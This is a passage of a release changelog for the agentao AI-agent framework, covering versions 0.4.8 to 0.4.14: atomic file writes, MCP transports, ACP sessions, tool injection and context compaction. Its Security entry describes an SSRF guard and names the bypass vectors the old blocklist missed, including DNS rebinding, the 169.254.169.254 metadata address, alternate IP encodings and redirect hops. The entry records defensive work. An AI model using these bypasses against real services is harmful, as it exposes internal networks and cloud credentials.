  batch discards its earlier siblings' results too, and re-running a
  `write_file` that already succeeded is its own kind of damage. (#128)

- **`write_file` can no longer destroy a file it was only meant to update.**
  `LocalFileSystem.write_text` used a plain `open(path, "w")`, which truncates
  *before* writing — an interruption in between (Ctrl+C, host OOM, `kill`) left
  the user's source file empty or half-written. Existing files are now replaced
  via a sibling temp file and `os.replace`, atomic at the VFS level. A
  read-only target still raises `PermissionError`: rename permission lives on
  the *directory*, so without an explicit check the change would have silently
  defeated `chmod 444`. Not fsync'd — this closes the process-death window,
  not the power-loss one. (#128)

- **`edit_file` no longer hides that a match was ambiguous.** The tool counted
  occurrences of `old_text` and then discarded the count. First-match-wins is
  the deliberate contract; silently dropping the signal was not. The message
  now reports how many remain and, when `old_text` occurs in `new_text`,
  withholds the `replace_all=true` suggestion that would rewrite the
  just-edited site. An empty `old_text` is now refused outright — it matched at
  every position and would have inserted `new_text` between every character. (#128)

- **A failed background sub-agent no longer discards its work.** With
  incomplete runs now reported as `status="failed"`, `check_background_agent`'s
  failure branch returned only `error` — so a long background task that ran out
  of iterations lost everything it had produced. It now surfaces the partial
  `result` alongside the reason. Background records carry an explicit
  `incomplete_reason` field so every reader — the tool, `/agent status`, the
  dashboard, and any host reading `.agentao/background_tasks.json` — separates
  "the sub-agent crashed" from "the sub-agent stopped short but produced work"
  without guessing from the presence of `result`. `/agent status` prints the
  partial output under a *Did not finish* header rather than only the error,
  and the dashboard counts unfinished runs separately from genuine failures so
  the red number keeps meaning something. (#128, #129)

- **`agent.events()` silently registered nothing when replay was enabled.**
  `ReplayAdapter` wraps the transport but had no `subscribe`, so a host that
  turned on `replay.enabled` lost every `HostEvent` subscription it had made —
  the adapter's own docstring admitted the gap. It now forwards to the inner
  transport, returning a no-op unsubscribe when the inner transport has none.
  Affects every embedder running with replay on. (#126)

- **A turn cancelled mid-stream now reports `status: "cancelled"`.** When a
  cancellation token fired while the LLM was streaming, the model could return a
  normally-built empty message without raising, so the turn reached its ordinary
  ending site and emitted `TURN_END` with `status: "ok"` though it was
  interrupted. `runtime/turn.py` now reflects the cancellation in `status`, so
  the wire event and `agent.last_turn` both report it honestly (and a
  placeholder-vs-answer check does not read a cancelled turn as an answer). (#126)

- **`agentao run` no longer exits `0` on a turn that produced no answer.**
  A turn ending with an empty assistant message exited `0` and served the
  `[No response]` / `[No text response]` placeholder as if it were the model's
  answer; a turn the harness aborted after repeated length truncation or a
  doom loop did the same with its canned abort string; a final answer cut off
  mid-sentence at the token limit, and a turn whose LLM call failed outright
  (returning the `[LLM API error: …]` notice), likewise exited `0`. Automation
  reading `final_text` could not distinguish any of these from a real answer.
  All now exit `1` with a precise `error.type` — `empty_response` when the
  model said nothing, `length_truncated` / `doom_loop` when the harness halted
  a non-converging turn, `runtime_error` (with `error.reason: "llm_error"` and
  the provider's actual message) when the LLM call failed. Note that such a
  turn may have run tools first: `tool_calls` reports how many, and their side
  effects have already landed, so a non-zero exit does **not** imply an
  untouched workspace. (#126)

---

## [0.4.14] — 2026-07-02

A **feature release** on top of 0.4.13. The headline is MCP transport work —
Streamable HTTP support and finer per-call MCP timeouts — plus a `/thinking`
command, a Jina `web_search` backend, and three provider/sub-agent robustness
fixes.

**Breaking (config behavior):** a bare `url` in `.agentao/mcp.json` now defaults
to the **Streamable HTTP** transport instead of SSE. Legacy SSE endpoints must
add `"type": "sse"`. That is the only break; everything else upgrades in place.

### Added

- **MCP Streamable HTTP transport.** The MCP client now connects over Streamable
  HTTP — the current MCP-spec transport that replaces the deprecated HTTP+SSE
  transport — via the canonical `streamable_http_client`. Transport is selected
  by an optional `type` field (`"stdio"` / `"http"` / `"sse"`, with
  `"streamable-http"` / `"streamable_http"` aliases). An unknown `type`, or a
  transport missing its required key, **fails closed** (`McpTransportConfigError`)
  rather than silently connecting to the wrong protocol. The ACP handshake now
  advertises `mcpCapabilities.http: true` and `session/new` accepts `http` MCP
  entries. CLI: `/mcp add [--http|--sse] <name> <url>`. (#120)
- **Split MCP timeouts.** `timeout` in `mcp.json` now accepts either an int
  (legacy — the connect/startup budget) or `{ "startup": int, "request": int }`.
  `request` bounds each tool call after init (previously unbounded); `startup`
  bounds the whole connect **and** the `initialize()` / `list_tools()` handshake
  for both transports. Backward compatible. (#119)
- **MCP `structuredContent` fallback.** A tool that returns `content: []` plus
  `structuredContent` no longer hands the model an empty string — the structured
  payload is serialized to JSON when there are no content blocks (content blocks
  still win when present). (#119)
- **`/thinking [minimal|low|medium|high|off]`** sets the model's reasoning
  effort (the `reasoning_effort` request field) on the live client's
  `extra_body`; sub-agents launched afterward inherit it, and `off` restores the
  provider default. The active level shows in the status bar. (#113)
- **Jina `web_search` backend + auto fallback chain.** `web_search` adds a
  `jina` backend (keyless; a `JINA_API_KEY` only lifts rate limits) and, in auto
  mode, retreats on *error* through jina → bocha → duckduckgo. An explicit
  `backend=` still pins exactly one backend with no fallback. Each fallback is
  surfaced in the result and logged. (#114)
- **`AGENTAO_WEB_FETCH_ALLOW_CIDRS`** — an opt-in `web_fetch` SSRF allowlist of
  non-globally-routable CIDRs (the escape hatch for hosts behind a fake-IP proxy
  such as Clash/V2Ray). Applied to the initial URL and every redirect hop,
  scoped (allowlisting `198.18.0.0/15` does not also permit `169.254.169.254`),
  and logged at startup. Default empty = fully strict. (#114)

### Changed

- **BREAKING — MCP bare-`url` default flipped to Streamable HTTP.** A server
  entry with a `url` and no `type` connected over SSE before 0.4.14; it now
  connects over Streamable HTTP. Add `"type": "sse"` to keep a legacy SSE
  endpoint. An inferred-HTTP handshake failure prints an actionable "try
  `type: sse`" hint (suppressed for explicit `http`, for auth failures, and for
  non-MCP endpoints). (#120)

### Fixed

- **Sub-agent tool lifecycle events now carry the real `call_id`** (plus
  status / duration / error) end-to-end, so a same-named parallel tool batch
  (e.g. four concurrent `read_file`) can be traced start→finish, and a failed or
  denied sub-agent tool is no longer reported as a hardcoded success. (#112)
- **Streamed tool calls without an `index` field** (emitted by some
  OpenAI-compatible / self-hosted providers) are keyed by synthetic
  stream-stable ids instead of collapsing onto a single `None` key — fixing
  garbled arguments across parallel calls and a finalization crash on streams
  that mix indexed and index-less deltas. (#117)
- **Empty / whitespace tool-call names no longer trigger a catalog-dump priming
  loop.** Weak local models primed by tool-call syntax sitting in file or tool
  content emitted blank-named calls that were answered with the full tool
  catalog, inflating context on every retry; they now get a terse anti-priming
  reply (no catalog) with a hard stop, while a genuine non-empty typo still gets
  the catalog to self-correct. (#118)

---

## [0.4.13] — 2026-06-24

A **feature release** on top of 0.4.12 adding `/goal` long-task continuation,
plus a frontmatter-robustness fix. No public Python-API, schema, or config
break; upgrade in place.

### Added

- **`/goal` — long-task continuation with a time/turn budget.** State an
  objective once and the CLI drives a host-owned continuation loop toward it
  across turns until the agent marks it complete/blocked (via an injected,
  read-only `update_goal` tool) or a time/turn budget trips (one wrap-up turn).
  Subcommands `show`/`budget`/`pause`/`resume`/`edit`/`clear`; flags
  `--for <duration>` / `--turns <n>` / `--unbounded`. State persists to
  `.agentao/goal.json`. Built from existing harness primitives — the harness
  stays goal-agnostic; budgets are pure host-side time/turn accounting (no
  token budgets), and it deliberately does **not** use the plugin
  `Stop`/`force_continue` path. New developer-guide chapter 4.8 documents the
  host-orchestration pattern for other hosts. (#109)

### Fixed

- **Malformed SKILL.md / plugin frontmatter now warns instead of being silently
  dropped.** A frontmatter block that fails to parse surfaces a warning rather
  than being discarded without trace. (#108)

---

## [0.4.12] — 2026-06-19

An **ACP-surface + internal-cleanup** release on top of 0.4.11. The ACP server
gains G4 session/update emissions (permission modes, task plan) and replays
`todo_write` as a plan on `session/load`; the rest is an evidence-backed
optimization pass (packaging slim-down, hot-path token counting, two latent cwd
bugs fixed) plus duplication cleanup. No public Python-API, schema, or config
break; upgrade in place.

### Added

- **ACP G4 — permission modes and the task plan are surfaced as
  `session/update`.** The server now emits the active permission mode and the
  current task plan over `session/update`, and replays a recorded `todo_write`
  as a `plan` update on `session/load`, so a reconnecting client reconstructs
  plan state. (#101, #102)

### Changed

- **Packaging: removed five dead optional extras.** `[pdf]` / `[excel]` /
  `[image]` / `[crypto]` / `[google]` had zero in-tree consumers and dragged
  grpc/protobuf, pandas/numpy, etc. into `[full]` for nothing. They are dropped
  from `[project.optional-dependencies]` and from `[full]`, which now closes
  over `cli + web + i18n + crawl4ai + tokenizer` only (122 → 106 packages in the
  CI freeze baseline). `pip install 'agentao[pdf]'` (etc.) no longer resolves;
  the Gemini path was always OpenAI-compatible and never imported `google-genai`.
  See `docs/design/optimization-opportunities-review.md` (T1.1).
- **Internal consolidations and hot-path tidy-ups (behavior-preserving).**
  `_heuristic_token_count` drops its per-character Python loop for an
  integer-exact vectorized count (T1.2); both compaction predicates share one
  per-iteration token estimate instead of computing it twice (T1.3);
  `factory.resolve_provider_name()` unifies the `LLM_PROVIDER` read across the
  factory / diagnostics / CLI (T2.2); a new `split_subcommand()` /
  `unknown_subcommand()` collapse the duplicated CLI dispatch preamble/footer
  (T2.4); the pure-Python search fallback shares the match-formatting helper
  (T2.6); a new ACP `resolve_session()` backs both `require_active_session` and
  `session/cancel` (T2.1); the `session/update` envelope is centralized in one
  helper (#104); and the replay back-compat comment is regrouped so the live
  `*_replay()` API is no longer mislabeled "remove in 0.5.0" (T1.5).

### Fixed

- **ACP: `session/update` `schema_version` is typed as `int`, not `str`.** (#103)
- **CLI: `.agentao/settings.json` is read *and* written against the resolved
  project root.** Previously both `_load_settings` and `_save_settings` used a
  cwd-relative `Path(".agentao")`, so a CLI launched from a subdirectory
  persisted `mode` to a file the factory never reads. Both now go through
  `replay.config.settings_path()` bound to the agent's frozen
  `working_directory`. (T2.3)
- **Tools: `CodebaseInvestigatorTool` resolves its directory against the session
  `working_directory`.** It used a raw `Path(directory).expanduser()`, bypassing
  the per-session cwd binding the base resolver enforces; it now uses
  `_resolve_directory`, closing a latent ACP per-session-cwd leak. (T2.5)

---

## [0.4.11] — 2026-06-14

### Changed

- **`AGENTAO.md` now drops a leading YAML frontmatter block before injecting
  it into the system prompt.** Previously the file was read verbatim, so a
  frontmatter block carried over from a Cursor rule or another tool's
  instruction file (`---\nname: ...\n---`) leaked into the prompt as literal
  text. `load_project_instructions` now routes the contents through a new
  `agentao.prompts.strip_frontmatter()` helper. Stripping is conservative — it
  only fires when the document genuinely opens with a frontmatter *mapping*
  (opening `---` fence + YAML mapping + closing `---` fence); an absent block,
  malformed YAML, or a stray `---` thematic break wrapping prose is left
  untouched so real instructions are never silently dropped. The disk-read
  path only; a host-injected `project_instructions=` string stays the host's
  responsibility. The ignored-frontmatter case is logged at INFO.

- **Consolidated five copies of the YAML frontmatter parser (internal,
  behavior-preserving).** The private `_parse_yaml_frontmatter` was duplicated
  across `skills/installer.py`, `skills/manager.py`, `agents/manager.py`, and
  `embedding/plugins/resolvers/{agents,skills}.py`, having drifted on value
  coercion, body stripping, and malformed-YAML fallback. All now delegate to a
  single `agentao.frontmatter.parse_frontmatter(content, *, coerce_str=False)`:
  `coerce_str=True` for the skill / plugin loaders (string values), the native
  default for the agent loaders (so `tools: [read_file]` stays a list). The
  shared parser adopts the safest behavior of the five — a malformed or
  non-mapping block degrades to `{}` instead of raising `AttributeError`. (The
  AGENTAO.md `strip_frontmatter` helper stays separate by design: it uses a
  stricter, line-anchored fence match for free-form prose.)

---

## [0.4.10] — 2026-06-14

### Added

- **Host LLM request passthrough: `Agentao(extra_body=...)`.** The LLM request
  kwargs were a closed set, so a host could not reach `reasoning_effort` /
  `top_p` / `seed` / `response_format` or any provider-specific body field
  without subclassing `LLMClient` or monkeypatching — both off the
  `agentao.host` contract. `extra_body` is the SDK-blessed escape hatch, now a
  first-class harness primitive. (#91)
  - Forwarded verbatim to the OpenAI SDK `.create()` body on both the
    non-streaming and streaming paths via a single `_build_request_kwargs()`
    (de-dups the previously closed kwargs dict); omitted when empty so requests
    stay byte-identical.
  - **Keyword-only** on the constructor so it never shifts the legacy
    positional callback args; mutually exclusive with `llm_client=` (a loud
    `ValueError`, not a silent no-op); deep-copied at construction so a host
    mutating a nested value it still holds cannot alter in-flight requests.
  - Sub-agents inherit it via the `_llm_config` snapshot. `reconfigure()`
    preserves it across a model switch with **no auto-recovery latch** — the
    host owns dropping model-specific keys (a stale `reasoning_effort` will 400
    until cleared), unlike the `omit_temperature` / `max_completion_tokens`
    latches that are reset.
  - Logged with recursive credential redaction (exact lower-cased key-name
    match over dict/list/tuple; covers body and header-style names like
    `x-api-key`, `authorization`, `client_secret`) so a benign `*_tokens` key
    is not over-redacted.
  - Env var `LLM_EXTRA_BODY` (JSON object; malformed or valid-but-non-object →
    warn + skip; empty → unset). `extra_headers`, `settings.json`, and a
    `/param` command are deferred (§8).
  - Design: `docs/design/host-llm-extra-params.md` / `.zh.md`.

### Changed

- **Context-window threshold checks anchor to the real Tier-1 prompt-token
  count.** `needs_compression` / `needs_microcompaction` re-encoded the entire
  history through tiktoken twice per turn even though the real `prompt_tokens`
  from the prior API response was already recorded and went unused. The
  threshold estimate now reuses that count for the already-sent prefix and
  locally estimates only the messages appended since. (#90)
  - Behavior note: the Tier-1 count includes system + tool-schema tokens the
    old local estimate omitted, so thresholds now fire on the true prompt
    size — marginally earlier and more accurate.
  - The anchor is invalidated on every history-replace path — full
    compression, microcompaction (previously a latent staleness bug),
    `/sessions resume`, ACP session load, in-loop overflow recovery, manual
    `/compact`, `clear_history`, and model/provider switch — via a single
    `invalidate_token_anchor()` helper that keeps the paired `(count, tokens)`
    invariant. A malformed provider `prompt_tokens` field falls back to the
    full local estimate rather than crashing the threshold path.

### Fixed

- **Context-overflow detection hardened with a provider table + negative
  guard.** `is_context_too_long_error` was a 7-phrase substring matcher with no
  negative guard: it missed overflow errors from xAI / Google / Bedrock /
  OpenRouter / Together / Mistral / llama.cpp / LM Studio / Kimi / Ollama, and
  its fallback phrase "too many tokens" misclassified Bedrock throttling
  (`ThrottlingException: Too many tokens...`) as overflow — triggering a
  destructive history compaction on a transient error. Rewritten as a two-tier
  compiled-regex table: a broadened positive pattern set, plus a negative set
  (throttling / rate limit / 429 / 503) checked first that short-circuits to
  `False`. Adds 22 positive provider cases + 5 guard cases. (#88)
- **Compaction summary now closes with an end-of-summary marker.** The summary
  was opened by the `[Compact Boundary]` system message but had no terminator,
  so the summarizer's "## 9. Next Step" section could read as a live
  instruction and the kept messages after it blurred into the summary. A
  `SUMMARY_END_MARKER` plus a one-line "historical context, resume below, do
  not re-execute completed work" frame gives the block a symmetric open/close
  bracket; on re-summarization the marker and frame are stripped (anchored on
  the `[Conversation Summary]` prefix) so they never accumulate or truncate an
  unrelated message that merely contains the marker substring. (#89)

### Security

- **Resolve-based SSRF guard for `web_fetch`.** The only SSRF defense was the
  `PermissionEngine` string blocklist, matched on the original URL at the
  plan-phase gate — it missed hostnames that *resolve* to private / loopback /
  link-local addresses (DNS rebinding, public names pointed at `127.0.0.1` /
  `169.254.169.254`), alternate IP encodings, and redirect hops into the
  internal network (the client used `follow_redirects=True` with no per-hop
  check); 8 of 13 bypass vectors slipped through. New
  `agentao/security/url_policy.py`: `validate_outbound_url()` resolves the host
  and rejects any non-global address, normalizes the hostname (trailing dot /
  case), rejects local/internal names, single-label hosts and embedded creds,
  and unwraps v4-mapped / 6to4 / NAT64 IPv6 forms; `guarded_get()` drives the
  redirect chase with `follow_redirects=False` and re-validates every hop. Both
  are wired into `WebFetchTool.execute()`; the static blocklist stays as the
  I/O-free first layer (defense in depth). (#92)

---

## [0.4.9] — 2026-06-10

### Added

- **Host tool injection: `Agentao(extra_tools=..., disable_tools=...)`.** Two
  first-class, construction-time kwargs on the embedded-host contract for
  adding, replacing, and hiding tools — replacing post-construction pokes at
  the runtime `agent.tools.register(...)`.
  - `extra_tools` — pre-built `Tool` / `AsyncToolBase` instances, registered as
    the true final pass (after built-in, MCP, and agent tools) so a same-named
    entry overrides a built-in or agent tool. Injected tools inherit the same
    working-directory / filesystem / shell capability binding as built-ins.
    Names using the reserved `mcp_` prefix raise (MCP replacement stays on
    `mcp_manager=` / `extra_mcp_servers=`); duplicates raise.
  - `disable_tools` — a set of built-in tool names to skip registering. A typo
    or unknown name raises at construction (validated against the static
    `BUILTIN_TOOL_NAMES` set) rather than silently no-op'ing. It only skips
    built-in registration — not a global denylist, not a security boundary
    (that stays with the permission engine).
  - `WebSearchTool(backend=..., api_key=...)` — explicit constructor args now
    take precedence over the `BOCHA_API_KEY` env var, so two in-process
    Agentao instances can use different search backends. Pass a configured
    instance via `extra_tools=[...]`.
  - `Tool`, `AsyncToolBase`, `RegistrableTool` are now re-exported from
    `agentao.host` as a stable import path for host tool authors.
  - Design: `docs/design/host-tool-injection.md` / `.zh.md`.

- **Runtime tool injection: `Agentao.add_tool` / `remove_tool`.** The
  post-construction dual of `extra_tools=` / `disable_tools=`, for hosts that
  add or drop a tool between `chat()` / `arun()` calls without rebuilding the
  agent (e.g. long ACP sessions). (#65)
  - `add_tool(tool, *, replace=False)` routes through the same validation +
    capability binding as `extra_tools=` (never a "bare" tool). `replace=False`
    + a name clash raises (stricter than the runtime `register`'s
    warn-and-overwrite); `replace=True` overrides a built-in / agent / extra
    tool with an INFO audit line.
  - `remove_tool(name) -> bool` unregisters via the new
    `ToolRegistry.unregister(name)`; an unknown name returns `False` instead of
    raising. It shrinks the model-visible schema — not a security boundary.
  - Reserved namespaces (`mcp_` prefix, plus the plan-mode `plan_save` /
    `plan_finalize`) are rejected by both `add_tool` (incl. `replace=True`) and
    `remove_tool` — closing the `add_tool(name="plan_save", replace=True)`
    loophole. The plan-name reservation also tightens construction-time
    `extra_tools=`.
  - Visibility: the tool schema is snapshotted once per `chat()` / `arun()`
    call, so changes take effect on the **next** call, never mid-turn.
  - Design: `docs/design/runtime-tool-injection.md` / `.zh.md`.

- **Host tool allowlist: `Agentao(enabled_tools=...)`.** The additive dual of
  `disable_tools=` — declare the minimal tool set to keep instead of
  enumerating everything to drop. Closes two gaps a blocklist can't: it's
  concise for a minimal core, and a built-in added later can't silently leak
  in (not listed → excluded). It also reaches agent-path tools at construction
  time, which `disable_tools` cannot.
  - `enabled_tools=None` (default) keeps today's behavior. Any iterable —
    including the empty set — *enables* the allowlist (`is not None`
    semantics): after registration, every built-in / agent-path tool whose
    name is absent is pruned.
  - Scope is agentao-owned tools only: `extra_tools` (host injected them
    explicitly), MCP (`mcp_*`), and plan-only tools are always kept. Minimize
    MCP at the MCP layer instead.
  - Mutually exclusive with `disable_tools` (passing both raises). Reserved
    names (`mcp_` prefix, plan-only) raise at construction; unknown names raise
    after registration (typo guard against the live registry — sharper than
    `disable_tools` since a bad allowlist name silently excludes a tool).
  - Design: `docs/design/host-tool-allowlist.md` / `.zh.md`.

- **MCP connect-time preflight: fast-fail when a remote `url` is not an MCP
  endpoint.** A misconfigured `url` in `mcp.json` pointing at a plain web page
  (website, login portal, wrong path) used to stall `connect_all()` for the
  full SSE `timeout` (default 60 s) before failing opaquely. `_connect_sse`
  now runs a cheap 5 s HEAD probe (GET fallback on 405/501) and rejects a 2xx
  response advertising a definite non-MCP content type with an actionable
  `NonMcpEndpointError`. Detection is allow-list based (`application/json` /
  `text/event-stream`) and strictly best-effort: missing/empty content type,
  non-2xx status, or any transport error passes through — the real handshake
  stays authoritative. (#71)

- **ACP server startup resume: `agentao --acp --resume [SESSION_ID]`.** The
  ACP server can reattach to a persisted session: a one-shot
  `ResumeDirective` is consumed by the first `session/new`, which hydrates
  and replays the saved history (reusing the `session/load` loader) and
  returns the persisted `sessionId`; later `session/new` calls behave
  normally. The fallback is permissive — empty store, unknown id,
  corrupt/unreadable file, or an already-active id all degrade to a fresh
  session (logged at WARNING) rather than failing the client's first
  `session/new`. Hosts get the same seam via
  `AcpServer(resume_directive=...)`. (#76)

### Changed

- **Split six oversized modules into focused, cohesive units (internal,
  behavior-preserving).** No public API, runtime behavior, or import path
  changed — method/class bodies moved verbatim and every historically
  imported name is re-exported from its original module. (#63)
  - `agent.py`: the ~246-line `Agentao.__init__` is now a short sequence of
    ordered phase helpers (`_validate_construction_args`, `_init_mcp_sources`,
    `_init_session_state`, `_init_replay`, `_wire_tooling`).
  - `cli/diagnostics_cli.py` (862 lines) → a `cli/diagnostics/` package
    (`models` / `loaders` / `collectors` / `render` / `commands`); the old
    module is now a thin re-export shim.
  - `acp/transport.py` (950 lines) → `ACPTransport(_ReplayMixin,
    _InteractionMixin)` plus a shared `_transport_helpers` module.
  - `llm/client.py` (890 → 688 lines): request/response logging moved to a
    `_LoggingMixin` (`agentao/llm/_logging.py`).
  - `acp_client/client.py` (937 → 779 lines): the exception hierarchy moved to
    `acp_client/errors.py`.
  - `plugins/hooks/_dispatcher.py` (756 → 542 lines): the structured-stdout
    parsers moved to a `_OutputParsingMixin` (`_output_parsing.py`).

- **Vision degradation rewrites rejected image turns as `<attachment>` tags.**
  When a model rejects image input, the retry now rewrites the user turn with
  one self-closing `<attachment uri="..." mimetype="..."/>` tag per image
  appended at the end of the message (uri from the image's `_source`, else
  `inline-image-N`; attribute-escaped) instead of the previous bracketed
  prose + bullet list. Canonical format documented as dev-guide appendix A.1
  "Image input and vision degradation" (EN+ZH); the engine enforces no
  size/count caps — hosts must. (#84)

- **docs/ reorganized into an audience-oriented layout.** 11 subdirs + 14
  loose top-level files restructured into seven purpose dirs — `start/`,
  `guides/`, `reference/`, `design/`, `releases/`, `migration/`, `history/` —
  with filenames normalized to kebab-case. The code-coupled `schema/` dir is
  intentionally unchanged (tests read it by hardcoded path). (#80)

### Fixed

- **De-flake the ACP-client nonblocking-serialization subprocess test.**
  `test_prompt_once_server_busy_during_nonblocking_turn`'s final post-cancel
  `prompt_once` used a 5 s budget; under CI contention on the Python 3.12
  runner the real subprocess round-trip occasionally exceeded it
  (`AcpClientError: timeout waiting for session/prompt response`). Bumped to
  the file's existing 10 s "slow round-trip" budget. Test-only; no runtime
  change.

- **Subprocess timeouts now kill the whole process tree (search, plugin
  hooks, shell).** A bare `subprocess.run(timeout=)` signals only the direct
  child, so a grandchild holding the captured pipe (Windows `git`
  credential helpers, a user hook backgrounding a process) hung
  `communicate()` past the timeout — five parallel hangs saturated the tool
  pool and wedged ACP-stdio turns until the client dropped the connection.
  New shared `capabilities/process.run_captured()`: own process
  group/session, explicit stdin handling (`input=` over a pipe, else
  `DEVNULL` so a child can never read the JSON-RPC channel),
  `kill_process_tree()` on timeout (`taskkill /T` on Windows, `killpg(pid)`
  elsewhere — never `getpgid`, which races a zombie child), and
  `errors="replace"` decoding. `search_file_content` and the plugin hook
  dispatcher route through it; `LocalShellExecutor.run` keeps its streaming
  loop but shares `kill_process_tree`. (#73, #74, #75)

- **ACP sessions persist on server shutdown.** When an ACP client stopped an
  agentao server subprocess, chat history was dropped (unlike the CLI, which
  saves on session end). `AcpSessionState.close()` now persists the
  conversation keyed by the ACP `sessionId` (so `session/load` can resume
  it) before cancelling the turn token, and the bundled `acp_client` closes
  the server's stdin first so its read loop reaches the save path before
  SIGTERM/SIGKILL escalation. Shared `persist_agent_session()` helper keeps
  the CLI and ACP teardown paths in one place. (#78)

- **Sub-agent construction no longer crashes on `working_directory`.**
  `AgentToolWrapper._run_sync` built the sub-`Agentao(...)` without
  `working_directory` — required since 0.3.0 — so every sub-agent invocation
  raised `TypeError`. The parent's project root is now threaded through
  (`create_agent_tools` passes `working_directory=self.project_root`), with a
  regression test on the construction kwarg. (#80)

- **Session resume no longer rebinds the persisted model.** A session stores
  only the model *name*, never its provider, so re-applying it onto the
  current process's provider could yield an inconsistent `(provider, model)`
  pair that fails on the next LLM call. Both resume paths (CLI
  `/sessions resume`, ACP `session/load` / startup resume) now keep the
  process-default model; the saved name is still persisted and shown for
  reference. (#81)

- **SKILL.md relative paths resolve against the skill directory.** Skill
  instructions referencing `scripts/foo.py` failed whenever cwd ≠ skill
  directory — the common case, since skills install under
  `~/.agentao/skills/` or `<project>/.agentao/skills/`. Fixed at the
  activation layer so every skill (including third-party) self-heals:
  `activate_skill` and the per-turn skills context now report
  `Skill directory: <abs path>` plus the resolution rule, `scripts/` is
  enumerated alongside `references/`/`assets/` (hidden files and
  `__pycache__` skipped, listings capped with an explicit truncation
  marker), plugin-command entries are exempted (a shared `commands/` folder
  is not a skill directory), and skill paths are resolved to absolute at
  load. The bundled `ocr` example carries PEP 723 inline metadata so
  `uv run` works from any cwd. (#83, #85)

---

## [0.4.8] — 2026-05-30

### Changed

- **ACP `session/set_mode` uses the standard `modeId` field and accepts
  unknown values.** The ACP-standard field is `modeId` (not the pre-existing
  non-standard `mode`), and a `modeId` is a UI/behavioural selector that need
  not be an Agentao permission preset. The handler now reads `modeId`, applies
  a `PermissionEngine` preset **only** on an exact match (`read-only` /
  `workspace-write` / `full-access` / `plan`), and **persists + echoes** any
  other value without changing permission posture — so a client mode like
  DeepChat's `code` / `ask` round-trips instead of being rejected with
  `-32602`. A non-preset `modeId` needs no permission engine; a recognized
  preset still does. `AcpSessionSetModeRequest.modeId` /
  `AcpSessionSetModeResponse.modeId` are now open strings (snapshot
  `docs/schema/host.acp.v1.json` bumped). The permission-axis split and
  `availableModes` / `currentModeId` + `current_mode_update` remain deferred
  to their own design.
- **ACP `initialize` advertises extensions through `_meta`, not a top-level
  `extensions` array.** The ACP-standard `initialize` response carries only
  `protocolVersion` / `agentCapabilities` / `agentInfo` / `authMethods`;
  extension data belongs under `_meta`. Agentao now returns its
  `_agentao.cn/ask_user` advertisement under
  `_meta["_agentao.cn/extensions"]` (vendor-namespaced so it never collides
  with another extension's `_meta` payload) instead of the non-standard
  top-level `extensions: [...]`. `AcpInitializeResponse` drops the
  `extensions` field for an open `_meta` object (`AcpInitializeMeta`); the
  schema snapshot (`docs/schema/host.acp.v1.json`) is bumped. Agentao's own
  `acp_client` never read `extensions`, so no client code changes; a
  schema-following host that still sends a top-level `extensions` is now
  rejected (`extra="forbid"`).

### Fixed

- **Silence jieba's `SyntaxWarning` noise on first Chinese-text recall.**
  jieba 0.42.1 (its latest and last PyPI release) uses non-raw regex
  literals that Python 3.12 flags as `SyntaxWarning: invalid escape
  sequence` when its modules first compile — surfacing in the terminal the
  first time CJK memory retrieval imports it. Routed every jieba import in
  `memory/retriever.py` through a single `_import_jieba()` helper that mutes
  `SyntaxWarning` at the import chokepoint (jieba pulls in `finalseg` at
  module top, so one wrap covers all three warnings). No behavior change;
  other warnings are untouched.
- **Robust home-directory resolution when `$HOME` is unset.** Added
  `agentao.paths.user_home()` — `Path.home()` with a fallback to
  `$HOME` / `USERPROFILE` and finally the system temp dir, so an
  environment that can't resolve a home directory (stripped service
  accounts, some container/CI sandboxes, headless ACP launches) no longer
  raises `RuntimeError`. The fallback is a *private, per-user* temp
  subdirectory created `0700` and validated for ownership/permissions
  (a pre-existing world/group-accessible path is abandoned for a fresh
  `mkdtemp`), so a co-tenant on a shared host can't plant config/plugins
  at a predictable path for us to load. `user_root()` now routes through
  it, and the
  scattered direct `Path.home()` call sites (memory dictionary/skills
  paths, the skills registry, plugin discovery, the sandbox config, the
  log-handler fallback, the CLI history file) go through `user_home()` /
  `user_root()` — fixing the import-time crash risk where module-level
  `~/.agentao` constants resolved `Path.home()` at import. Subsystem
  constructors still take explicit roots (unchanged from the Issue 5
  no-implicit-fallback contract); this only hardens the path helpers
  themselves.

### Added

- **ACP model/provider switching that keeps secrets off the wire.** Added the
  ACP-standard `session/set_config_option` handler for `configId="model"`: a
  client switches model/provider by sending a `provider/model` *identifier*
  (e.g. `"openai/gpt-4o"`), and credentials are resolved **server-side**
  through a host-injectable `provider_resolver` — they never travel on the
  ACP wire (nor into `agentao.log`). The value is split on the *first* `/`
  (so `huggingface/meta-llama/Llama-3` → provider `huggingface`, model
  `meta-llama/Llama-3`); a bare value with no `/` is a model-only switch that
  keeps the current provider. Two mechanisms reject any credential-bearing
  field (`apiKey` / `baseUrl` / `_meta`): a handler whitelist (only
  `sessionId`/`configId`/`value` are read) **and** the
  `AcpSessionSetConfigOptionRequest` schema (`extra="forbid"`). The default
  resolver accepts **only** the configured `LLM_PROVIDER` (`{PROVIDER}_API_KEY`
  / `_BASE_URL`); any other provider id → `INVALID_REQUEST`. It never scans
  the environment for a provider list — multi-provider switching requires a
  host-injected resolver paired with a host-injected catalog
  (`AcpServer(provider_resolver=..., model_catalog=...)`). `session/new` and
  `session/load` now advertise the `model` `configOptions` (default catalog is
  the single current `provider/model`); a successful switch returns the
  refreshed `configOptions` in its **response only** — no
  `config_option_update` notification. Also added the vendor
  `_agentao.cn/set_model` (`{sessionId, model}`, free-form, secret-free,
  model-only) for "type any model" UX a `select` can't express; it shares the
  core `agent.set_model()` path. The existing `session/set_model` and
  `session/list_models` are kept unchanged as one-release compatibility
  endpoints. Host ACP schema gains `AcpSessionSetConfigOptionRequest/Response`,
  `AcpConfigOption`, `AcpConfigOptionChoice`, `AcpAgentaoSetModelRequest/Response`,
  and `configOptions` on the `session/new` / `session/load` responses
  (snapshot `docs/schema/host.acp.v1.json` bumped).
- **Multimodal image input through the turn.** `chat()` / `arun()` accept
  an optional `images=[{"data": <base64>, "mimeType": <type>}, ...]`. When
  present, the user turn is emitted as an OpenAI-style multimodal content
  list (a `text` part plus one `image_url` part per image with an inline
  `data:` URL) instead of a plain string; text-only turns are unchanged.
  The LLM request logger summarizes multimodal parts (`text (N chars)`,
  `image_url (N chars, inline base64)`) rather than dumping the raw base64
  blob into `agentao.log`. Image data arrives as standard content blocks,
  so this is decoupled from any specific ACP client.
- **ACP image input.** `session/prompt` now accepts ACP `image` content
  blocks (`{"type":"image","data":<base64>,"mimeType":...}`), rendering
  them into the multimodal turn via `agent.chat(images=...)`; text and
  `resource_link` blocks are unchanged and `audio`/embedded `resource`
  still raise `INVALID_PARAMS`. The `initialize` handshake now advertises
